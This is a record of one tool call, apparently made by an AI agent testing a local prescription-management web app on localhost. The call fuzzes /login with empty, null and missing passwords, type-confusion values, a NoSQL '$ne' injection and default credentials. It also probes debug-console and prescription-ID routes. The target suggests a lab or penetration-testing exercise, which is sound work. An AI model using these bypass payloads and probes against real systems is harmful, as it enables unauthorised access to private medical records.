# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_variants","params":{"body":"{{params(b)}}","concurrent":1,"content-type":"application/json","fuzztag":true,"max-body-size":500,"method":"POST","timeout":10,"url":"http://127.0.0.1:5003/login","variables":{"b":["{\"username\":\"admin\",\"password\":\"\"}","{\"username\":\"admin\"}","{\"username\":\"admin\",\"password\":null}","{\"username\":\"admin\",\"password\":[\"a\"]}","{\"username\":\"admin\",\"password\":{\"$ne\":\"x\"}}","{\"username\":\"guest\",\"password\":\"guest\"}","{\"username\":\"demo\",\"password\":\"demo\"}","{\"username\":\"patient\",\"password\":\"patient\"}","{\"username\":\"user\",\"password\":\"\"}","{\"username\":\"\",\"password\":\"\"}"]}},"reason":"测登录空口令/类型混淆/缺失字段变体","tool_name":"do_http_request"},{"identifier":"endpoint_variants","params":{"concurrent":4,"fuzztag":true,"max-body-size":600,"method":"GET","timeout":10,"url":"http://127.0.0.1:5003{{params(p)}}","variables":{"p":["/console","/__debugger__","/view_prescriptions/1","/view_prescription/1","/prescription?id=1","/view_prescriptions?id=1","/add_prescription/","/logout/","/user/1","/users","/prescriptions/1","/api/v1/prescriptions"]}},"reason":"探测调试控制台与处方资源 REST 路由","tool_name":"do_http_request"}],"identifier":"login_variants_and_endpoints"}
```

